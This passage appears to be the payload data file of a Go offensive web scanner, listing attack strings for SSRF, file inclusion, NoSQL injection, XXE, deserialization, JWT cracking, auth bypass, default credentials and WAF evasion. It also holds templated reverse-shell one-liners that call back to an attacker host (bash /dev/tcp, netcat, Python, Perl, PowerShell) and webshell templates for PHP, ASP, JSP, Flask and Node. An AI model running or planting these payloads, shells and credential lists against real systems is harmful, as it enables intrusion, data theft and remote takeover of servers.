	"dict://127.0.0.1:6379/info", "gopher://127.0.0.1:6379/_info",
	"http://127.0.0.1:8080/actuator/health", "http://127.0.0.1:2375/version",
	"http://127.0.0.1:2376/version", "http://127.0.0.1:11211/",
	"file:///proc/self/environ", "file:///proc/self/cmdline",
	"file:///etc/nginx/nginx.conf", "file:///etc/ssh/sshd_config",
	"file:///root/.ssh/id_rsa", "file:///var/run/secrets/kubernetes.io/serviceaccount/token",
	"http://169.254.169.254/metadata/instance?api-version=2021-02-01",
	"http://169.254.169.254/metadata/v1.json",
	"http://metadata.tencentyun.com/latest/meta-data/",
	"http://100.100.100.200/latest/meta-data/",
	"ftp://ftp.gnu.org/", "ldap://127.0.0.1:389/", "sftp://127.0.0.1:22/",
}

var ssrfInternalProbes = []string{
	"http://127.0.0.1:8080/", "http://127.0.0.1:80/", "http://localhost/",
	"http://127.0.0.1:3000/", "http://127.0.0.1:5000/", "http://127.0.0.1:9000/",
	"http://127.0.0.1:9090/", "http://0.0.0.0:8080/", "http://[::]:8080/",
	"http://10.0.0.1:80/", "http://172.16.0.1:80/", "http://192.168.1.1:80/",
}

// --- LFI data ---------------------------------------------------------------

var lfiEvidencePatterns = []namedPattern{
	{`root:.*:0:0:`, "/etc/passwd"},
	{`\[fonts\]`, "/windows/win.ini"},
	{`\[extensions\]`, "/windows/win.ini"},
	{`\[mail\]`, "/windows/win.ini"},
	{`root:`, "/etc/passwd"},
	{`www-data|xfs|nobody|daemon|bin:`, "/etc/passwd"},
	{`uid=\d+\([\w]+\)`, "cmd_exec"},
	{`gid=\d+\([\w]+\)`, "cmd_exec"},
}

var lfiTraversalPayloads = []string{
	"../../../../etc/passwd", "../../../../../../etc/passwd", "../../../../../etc/passwd",
	"../../../../etc/shadow", "../../../../etc/hosts", "../../../../etc/hostname",
	"../../../../proc/self/environ", "../../../../proc/self/cmdline",
	"..\\..\\..\\..\\windows\\win.ini", "..\\..\\..\\..\\..\\windows\\win.ini",
	"../../../../windows/win.ini", "../../../../boot.ini",
	"/etc/passwd", "/etc/hosts", "/etc/hostname", "/proc/self/environ",
	"....//....//....//....//etc/passwd", "..%2f..%2f..%2f..%2fetc%2fpasswd",
}

var lfiEncodingPayloads = []string{
	"%2e%2e%2fetc%2fpasswd", "%252e%252e%252fetc%252fpasswd",
	"..%c0%ae%c0%ae/etc/passwd", "..%c0%ae%c0%ae%c0%afetc/passwd",
	"..%252f..%252f..%252fetc/passwd", "....//....//....//etc/passwd",
	"..\\/..\\/..\\/etc/passwd",
}

var lfiPHPWrappers = []string{
	"php://filter/convert.base64-encode/resource=index.php",
	"php://filter/convert.base64-encode/resource=../config.php",
	"php://filter/convert.base64-encode/resource=/etc/passwd",
	"php://filter/read=convert.base64-encode/resource=config.php",
	"php://filter/convert.base64-encode/resource=../../../../etc/passwd",
	"php://filter/convert.base64-encode/resource=php://input",
	"php://fd/0", "php://input", "data://text/plain;base64,PD9waHAgZWNobyAnTEZJX1RFU1QnOz8+",
	"expect://id", "zip://uploads/evil.zip#shell.php",
}

var lfiPharPayloads = []string{
	"phar://uploads/image.jpg", "phar://uploads/evil.zip", "phar://./uploads/image.gif",
	"php://filter/convert.base64-encode/resource=phar://uploads/evil.zip",
}

var lfiLogPoisonPaths = []string{
	"/var/log/apache2/access.log", "/var/log/nginx/access.log", "/var/log/httpd/access_log",
	"/var/log/apache/access.log", "/var/log/nginx/error.log", "/var/log/auth.log",
}

var lfiProcFDPaths = func() []string {
	out := make([]string, 0, 50)
	for i := 0; i < 50; i++ {
		out = append(out, fmt.Sprintf("/proc/self/fd/%d", i))
	}
	return out
}()

// --- NoSQL injection data ---------------------------------------------------

var nosqliErrorPatterns = []string{
	`MongoError`, `MongoDB`, `E11000`, `Uncaught Mongo`, `MongoServerError`,
	`SyntaxError.*JSON`, `Unexpected token.*in JSON`, `Cannot convert`, `CastError`,
	`BSON`, `ObjectId`, `$where`, `unknown operator`, `bad query`, `errmsg.*not master`,
}

var nosqliErrorPayloads = []string{
	`'`, `"`, `{"$ne": ""}`, `{"$gt": ""}`, `{"$regex": ".*"}`, `{"$where": "1==1"}`,
	`' || '1'=='1'`, `' || '1'=='2'`, `'; return true; var x='`, `{"$ne": null}`,
	`{"$in": ["admin"]}`, `{"username": {"$ne": ""}, "password": {"$ne": ""}}`,
}

var nosqliBoolTruePayloads = []string{
	`' || '1'=='1' /*`, `' || 1==1|| '`, `{"$ne": null}`, `[$ne]=1`, `[$gt]=`,
	`' || true || '`,
}

var nosqliBoolFalsePayloads = []string{
	`' || '1'=='2' /*`, `' || 1==2|| '`, `[$ne]=x`,
}

var nosqliTimePayloads = []string{
	`'; sleep(2000); var x='`, `'; return sleep(2000); var x='`,
	`{"$where": "sleep(2000) || true"}`, `' || sleep(2) && '1'=='1`,
}

// --- XXE / deserialization / prototype pollution ----------------------------

var xxePayloads = []string{
	`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`,
	`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>`,
	`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:80/">]><foo>&xxe;</foo>`,
	`<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;]><foo/>`,
	`<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://127.0.0.1/oob.dtd"> %remote;]><root/>`,
	`<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd" parse="text"/></root>`,
}

var xxeEvidencePatterns = []string{
	`root:.*:0:0:`, `\[fonts\]`, `\[extensions\]`, `<!ENTITY`, `DOCTYPE`,
}

var deserPayloads = []string{
	`O:8:"stdClass":0:{}`, `a:1:{s:4:"test";s:4:"test";}`,
	`rO0ABXQABHRlc3Q=`, `aced00057372000474657374`, `Tzo4OiJzdGRDbGFzcyI6MDp7fQ==`,
	`{"@type":"java.lang.AutoCloseable"}`, `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://127.0.0.1:1099/x","autoCommit":true}`,
	`java.util.HashMap`, `__reduce__`, `cos\nsystem\n(S'id'\ntR.`,
}

var deserErrorPatterns = []string{
	`unserialize\(\)`, `__PHP_Incomplete_Class`, `java\.io\.ObjectInputStream`,
	`ClassNotFoundException`, `InvalidClassException`, `SerializationException`,
	`pickle`, `yaml`, `Expected.*object`, `deserializ`,
}

var protoPollutionPayloads = []string{
	`{"__proto__": {"polluted": "yes"}}`, `__proto__[polluted]=yes`,
	`constructor[prototype][polluted]=yes`, `__proto__.polluted=yes`,
	`{"constructor": {"prototype": {"polluted": "yes"}}}`,
}

var protoPollutionMarkers = []string{`"polluted":"yes"`, `"polluted": "yes"`, `polluted`, `__proto__`}

// --- JWT data ---------------------------------------------------------------

var jwtWeakSecrets = []string{
	"secret", "password", "123456", "admin", "jwt", "key", "secretkey", "your-256-bit-secret",
	"your-secret-key", "changeme", "test", "token", "supersecret", "12345678", "qwerty",
	"letmein", "s3cr3t", "mysecret", "auth", "jwtsecret", "private", "public", "dev", "prod",
	"default", "hs256", "HS256", "jwt_secret", "jwt-secret", "access_secret", "secret123",
	"P@ssw0rd", "iloveyou", "1234567890", "abc123", "123123", "admin123", "root",
}

// --- open redirect / CRLF / HPP / cache -------------------------------------

var redirectParams = []string{
	"next", "url", "redirect", "redirect_url", "redirect_uri", "redirectUrl", "return",
	"returnUrl", "return_to", "returnTo", "dest", "destination", "target", "to", "view",
	"continue", "callback", "callback_url", "goto", "link", "forward", "r", "u", "ref",
	"referer", "return_path", "back", "backUrl", "home", "site", "out", "image_url",
}

var redirectPayloads = []string{
	"https://evil.example.com/", "//evil.example.com", "http://evil.example.com",
	"/\\evil.example.com", "https://evil.example.com/%2f..", "///evil.example.com",
	"https://evil.example.com#@target", "//evil.example.com/%09", "javascript:alert(1)",
	"data:text/html,<script>alert(1)</script>", "%0d%0aLocation:%20https://evil.example.com",
}

var crlfPayloads = []string{
	"%0d%0aX-Injected: yes", "%0aX-Injected: yes", "%0d%0aSet-Cookie: injected=1",
	"\r\nX-Injected: yes", "%E5%98%8A%E5%98%8DX-Injected: yes",
	"test%0d%0aX-Injected:%20yes", "test%0aX-Injected:%20yes",
}

var hppPayloads = []string{
	"1&q=2", "1&id=2", "1&admin=true", "1&debug=1", "true&false", "1%26q=2",
}

var cacheHeaders = []string{
	"X-Forwarded-Host", "X-Forwarded-Scheme", "X-Forwarded-Proto", "X-Original-URL",
	"X-Rewrite-URL", "X-Host", "X-Forwarded-For", "X-Forwarded-Port", "Forwarded",
}

var cachePoisonValues = []string{
	"evil.example.com", "http://evil.example.com", "/admin", "1.2.3.4",
}

// --- auth / login data ------------------------------------------------------

var authAdminPaths = []string{
	"/admin", "/admin/", "/administrator", "/admin/login", "/admin/dashboard", "/manage",
	"/manager", "/management", "/dashboard", "/console", "/panel", "/wp-admin", "/wp-admin/",
	"/admin.php", "/admin/index.php", "/admin/home", "/admin/users", "/admin/config",
	"/api/admin", "/api/admin/users", "/internal", "/system", "/sysadmin", "/backend",
}

var authPathBypasses = []string{
	"/admin/", "/admin/.", "/admin/..", "/admin/.;/", "/admin/..;/", "/admin/%2e/",
	"/admin/%2e%2e/", "/admin/%2f", "/admin//", "/admin/%20", "/admin/%09",
	"/admin/..%2f", "/admin/..%252f", "/admin/%252e%252e/", "/admin;/",
	"/admin.json", "/admin%00", "/admin%00/login", "/Admin", "/ADMIN", "/admin/../admin",
	"/./admin", "//admin", "/admin?", "/admin#", "/admin/./", "/admin/%c0%ae/",
	"/;/admin", "/admin/..;/../admin", "/admin;foo", "/admin/.json", "/admin%23",
}

var authCookieTamperPayloads = []string{
	"admin", "admin=true", "is_admin=true", "role=admin", "user=admin", "userid=1", "uid=1",
	"authenticated=true", "logged_in=1", "isAdmin=1", "role=administrator", "id=1",
	"user_role=admin", "access_level=admin",
}

var authHeaderInjections = []string{
	"X-Forwarded-For: 127.0.0.1", "X-Real-IP: 127.0.0.1", "X-Originating-IP: 127.0.0.1",
	"X-Remote-IP: 127.0.0.1", "X-Remote-Addr: 127.0.0.1", "X-Client-IP: 127.0.0.1",
	"X-Forwarded-Host: localhost", "X-Forwarded-Server: localhost", "X-Host: localhost",
	"X-Original-URL: /admin", "X-Rewrite-URL: /admin", "X-Custom-IP-Authorization: 127.0.0.1",
	"X-Admin: true", "X-User: admin", "X-Role: admin", "X-Username: admin",
	"Referer: /admin", "Client-IP: 127.0.0.1", "Forwarded: for=127.0.0.1;host=localhost",
	"X-Forwarded-For: 127.0.0.1, 127.0.0.1", "X-Forwarded-For: localhost",
}

var authBypassMethods = []string{"POST", "PUT", "PATCH", "DELETE", "OPTIONS", "HEAD", "TRACE", "PROPFIND"}

var authMassAssignPayloads = []string{
	`{"is_admin": true}`, `{"admin": true}`, `{"role": "admin"}`, `{"roles": ["admin"]}`,
	`{"isAdmin": true}`, `{"is_staff": true}`, `{"is_superuser": true}`, `{"verified": true}`,
	`{"balance": 999999}`, `{"credits": 999999}`, `{"price": 0}`, `{"user_id": 1}`,
	`{"id": 1}`, `{"username": "admin"}`, `{"email": "admin@example.com"}`,
	`{"active": true}`, `{"approved": true}`, `{"status": "approved"}`,
}

var authDefaultCreds = [][2]string{
	{"admin", "admin"}, {"admin", "password"}, {"admin", "123456"}, {"admin", "admin123"},
	{"admin", "admin888"}, {"admin", "root"}, {"admin", "12345678"}, {"admin", "admin@123"},
	{"root", "root"}, {"root", "toor"}, {"root", "123456"}, {"administrator", "administrator"},
	{"administrator", "password"}, {"test", "test"}, {"test", "123456"}, {"guest", "guest"},
	{"user", "user"}, {"manager", "manager"}, {"tomcat", "tomcat"}, {"weblogic", "weblogic"},
	{"admin", "Admin@123"}, {"admin", "P@ssw0rd"}, {"admin", "admin@123456"},
}

var weakpassCreds = [][2]string{
	{"admin", "admin"}, {"admin", "123456"}, {"admin", "admin888"}, {"admin", "admin@123"},
	{"admin", "123456789"}, {"admin", "password"}, {"admin", "1234"}, {"admin", "12345"},
	{"admin", "abc123"}, {"admin", "888888"}, {"admin", "666666"}, {"admin", "12345678"},
	{"admin", "123123"}, {"admin", "000000"}, {"admin", "1qaz2wsx"}, {"admin", "admin123"},
	{"root", "root"}, {"root", "toor"}, {"root", "123456"}, {"test", "test"}, {"test", "123456"},
	{"administrator", "admin"}, {"admin", ""}, {"admin", "qwerty"}, {"admin", "123456a"},
	{"admin", "admin!@#"}, {"admin", "Aa123456"},
	{"sa", "sa"}, {"sa", "123456"}, {"postgres", "postgres"}, {"postgres", "123456"},
	{"oracle", "oracle"}, {"mysql", "mysql"}, {"admin", "admin@"}, {"admin", "123qwe"},
}

var loginPaths = []string{
	"/login", "/admin/login", "/admin/", "/signin", "/sign-in", "/auth/login", "/user/login",
	"/account/login", "/api/login", "/api/auth", "/api/auth/login", "/wp-login.php",
	"/admin.php", "/manager/html", "/console/login/LoginForm.jsp",
}

var loginFieldHints = map[string][]string{
	"user": {"username", "user", "email", "login", "account", "userid", "user_name", "name", "identifier"},
	"pass": {"password", "pass", "passwd", "pwd", "pass_word", "passcode"},
}

// --- reverse shell / webshell ----------------------------------------------

var reverseShellTemplates = []struct {
	Name string
	Cmd  string
}{
	{"bash", "bash -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1"},
	{"sh", "sh -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1"},
	{"bash-tcp", "bash -c 'bash -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1'"},
	{"nc", "nc -e /bin/sh {{LHOST}} {{LPORT}}"},
	{"nc-mkfifo", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {{LHOST}} {{LPORT}} >/tmp/f"},
	{"python3", "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{{LHOST}}\",{{LPORT}}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"},
	{"perl", "perl -e 'use Socket;$i=\"{{LHOST}}\";$p={{LPORT}};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'"},
	{"php", "php -r '$sock=fsockopen(\"{{LHOST}}\",{{LPORT}});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"},
	{"powershell", "powershell -NoP -NonI -W Hidden -Command \"$c=New-Object System.Net.Sockets.TCPClient('{{LHOST}}',{{LPORT}});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()\""},
	{"awk", "awk 'BEGIN {s=\"/inet/tcp/0/{{LHOST}}/{{LPORT}}\"; while(42) { do{ printf \"shell>\" |& s; if((s |& getline c)<=0) break; if(c==\"exit\") break; while((c |& getline)>0) print $0 |& s; close(c)}}'"},
}

var webshellTemplates = map[string]string{
	"php_cmd":      `<?php if(isset($_REQUEST['cmd'])){ echo "<pre>"; system($_REQUEST['cmd']); echo "</pre>"; } ?>`,
	"php_exec":     `<?php if(isset($_REQUEST['cmd'])){ echo "<pre>"; passthru($_REQUEST['cmd']); echo "</pre>"; } ?>`,
	"php_b64":      `<?php eval(base64_decode($_REQUEST['cmd'])); ?>`,
	"asp_cmd":      `<% if request("cmd")<>"" then CreateObject("WScript.Shell").Exec(request("cmd")).StdOut.ReadAll() %>`,
	"aspx_cmd":     `<%@ Page Language="C#" %><% if(Request["cmd"]!=null){ System.Diagnostics.Process.Start("cmd.exe","/c "+Request["cmd"]).StandardOutput.ReadToEnd(); } %>`,
	"jsp_cmd":      `<% if(request.getParameter("cmd")!=null){ java.io.InputStream in=Runtime.getRuntime().exec(request.getParameter("cmd")).getInputStream(); int a=-1; byte[] b=new byte[2048]; while((a=in.read(b))!=-1){ out.println(new String(b)); } } %>`,
	"python_flask": "from flask import Flask,request\nimport subprocess\napp=Flask(__name__)\n@app.route('/')\ndef x():\n    return subprocess.check_output(request.args.get('cmd','id'),shell=True).decode()\napp.run(host='0.0.0.0',port=5000)",
	"node_express": "const express=require('express');const{exec}=require('child_process');const app=express();app.get('/',(q,s)=>exec(q.query.cmd||'id',(e,o)=>s.send(o||String(e))));app.listen(3000)",
}

// --- miscellaneous engine data ---------------------------------------------

var graphqlPaths = []string{"/graphql", "/api/graphql", "/graphiql", "/api/graphiql", "/v1/graphql", "/query", "/api/query"}

var graphqlIntrospection = `{"query":"{__schema{queryType{name} mutationType{name} types{name kind fields{name args{name type{name kind ofType{name kind}}}}}}}"}`
var graphqlSimpleQuery = `{"query":"{__typename}"}`

var apiSpecPaths = []string{
	"/swagger.json", "/swagger/v1/swagger.json", "/v2/api-docs", "/v3/api-docs",
	"/api-docs", "/openapi.json", "/api/openapi.json", "/openapi.yaml", "/api/swagger.json",
	"/swagger-ui.html", "/swagger/index.html", "/docs", "/api/docs",
}

var uploadExtensions = []string{
	".php", ".php3", ".php4", ".php5", ".phtml", ".pht", ".phar", ".asp", ".aspx", ".ashx",
	".jsp", ".jspx", ".jspf", ".cfm", ".cgi", ".pl", ".py", ".rb", ".shtml",
}

var uploadContentTypes = []string{
	"image/jpeg", "image/png", "image/gif", "application/octet-stream", "text/plain", "image/svg+xml",
}

var smugglingVariants = []string{"clte", "tecl", "tete"}

var wafSignatures = []namedPattern{
	{`cloudflare`, "Cloudflare"},
	{`cf-ray`, "Cloudflare"},
	{`__cfduid|cf_clearance`, "Cloudflare"},
	{`akamai|ak-bmsc|akamai-grn`, "Akamai"},
	{`incap_ses|visid_incap|incapsula`, "Incapsula"},
	{`x-sucuri-id|sucuri`, "Sucuri"},
	{`x-cdn.*cloudfront|cloudfront`, "AWS CloudFront"},
	{`x-amz-cf-id`, "AWS CloudFront"},
	{`awselb`, "AWS ELB"},
	{`f5|big-ip|balsamiq|ts01`, "F5 BIG-IP"},
	{`imperva|secureiip|visid_incap`, "Imperva"},
	{`fortiweb|fortigate`, "FortiWeb"},
	{`barracuda`, "Barracuda"},
	{`mod_security|modsecurity|NOYB`, "ModSecurity"},
	{`360waf|qcloud|tencent|waf.tencent`, "Tencent WAF"},
	{`safedog|safe3|waf2`, "SafeDog"},
	{`yunsuo|yundun`, "Yunsuo"},
	{`aliyun|alibaba|wafcn`, "Alibaba WAF"},
	{`baidu|yunjiasu`, "Baidu WAF"},
	{`knownsec|ks-waf`, "Knownsec"},
	{`wallarm`, "Wallarm"},
	{`nginx.*waf`, "Nginx WAF"},
	{`openresty`, "OpenResty WAF"},
	{`waf|web application firewall|request blocked|access denied|forbidden`, "Generic WAF"},
	{`citrix|netscaler`, "Citrix NetScaler"},
	{`radware|appwall`, "Radware"},
	{`edgecast`, "EdgeCast"},
	{`x-waf`, "Generic WAF"},
}

var wafBlockPatterns = []string{
	`access denied`, `request blocked`, `blocked by`, `web application firewall`, `attention required`,
	`cloudflare`, `incapsula incident`, `your request has been blocked`, `forbidden`,
	`security check`, `challenge-platform`, `captcha`, `405 not allowed`, `406 not acceptable`,
	`request rejected`, `waf`, `拦截`, `禁止访问`, `安全狗`, `防火墙`,
}

var wafBypassPayloads = map[string][]string{
	"sqli": {
		"1' OR 1=1 -- ", "1'/**/OR/**/1=1-- -", "1'%0aOR%0a1=1-- -", "1%27%20OR%201%3D1--%20",
		"1' oR 1=1-- -", "1' OR '1'='1' -- ", "1' /*!50000OR*/ 1=1-- -", "1' UNION/**/SELECT/**/NULL-- -",
		"1' OR 0x31=0x31-- -", "1' || 1=1-- -", "1%2527%2520OR%25201%253D1--",
		"1' AND 1=1-- -", "1' OR 1=1#", "1' OR 1=1/*",
	},
	"xss": {
		"<script>alert(1)</script>", "<ScRiPt>alert(1)</sCrIpT>", "<img src=x onerror=alert(1)>",
		"<svg/onload=alert(1)>", "&#60;script&#62;alert(1)&#60;/script&#62;",
		"<scr<script>ipt>alert(1)</scr</script>ipt>", "<img src=x onerror=alert`1`>",
		"<body onload=alert(1)>", "<details open ontoggle=alert(1)>",
	},
	"lfi": {
		"../../../../etc/passwd", "....//....//....//etc/passwd", "%2e%2e%2fetc%2fpasswd",
		"..%252f..%252f..%252fetc%252fpasswd", "..%c0%ae%c0%ae/etc/passwd", "/etc/passwd",
		"php://filter/convert.base64-encode/resource=/etc/passwd",
	},
	"ssti": {
		"{{7*7}}", "{{7*'7'}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "{7*7}", "{{config}}",
		"{{request.application.__globals__}}",
	},
	"nosqli": {
		"{\"$ne\": \"\"}", "' || '1'=='1'", "' || '1'=='2'", "{\"$gt\": \"\"}", "{\"$where\": \"1==1\"}",
	},
}

var doctorTools = []string{"go", "python", "curl", "node", "nmap", "sqlmap", "ffuf", "nuclei", "tcpdump", "tshark"}

var patternCache sync.Map

func compiledNamed(list []namedPattern) []namedRegex {
	out := make([]namedRegex, 0, len(list))
	for _, p := range list {
		re, err := regexp.Compile("(?is)" + p.Re)
		if err != nil {
			continue
		}
		out = append(out, namedRegex{re: re, name: p.Name})
	}
	return out
}

type namedRegex struct {
	re   *regexp.Regexp
	name string
}

func matchNamed(list []namedRegex, text string) (string, bool) {
	for _, p := range list {
		if p.re.MatchString(text) {
			return p.name, true
		}
	}
	return "", false
}

func cachedCompiled(key string, build func() []namedRegex) []namedRegex {
	if v, ok := patternCache.Load(key); ok {
		return v.([]namedRegex)
	}
	v := build()
	patternCache.Store(key, v)
	return v
}

func matchList(patterns []string, text string) (string, bool) {
	key := fmt.Sprintf("list:%s", strings.Join(patterns, "\x00"))
	if v, ok := patternCache.Load(key); ok {
		return matchNamed(v.([]namedRegex), text)
	}
	list := make([]namedRegex, 0, len(patterns))
	for _, p := range patterns {
		if re, err := regexp.Compile("(?is)" + p); err == nil {
			list = append(list, namedRegex{re: re, name: p})
		}
	}
	patternCache.Store(key, list)
	return matchNamed(list, text)
}

func strContainsAnyFold(s string, subs []string) (string, bool) {
	ls := strings.ToLower(s)
	for _, sub := range subs {
		if sub != "" && strings.Contains(ls, strings.ToLower(sub)) {
			return sub, true
		}
	}
	return "", false
}
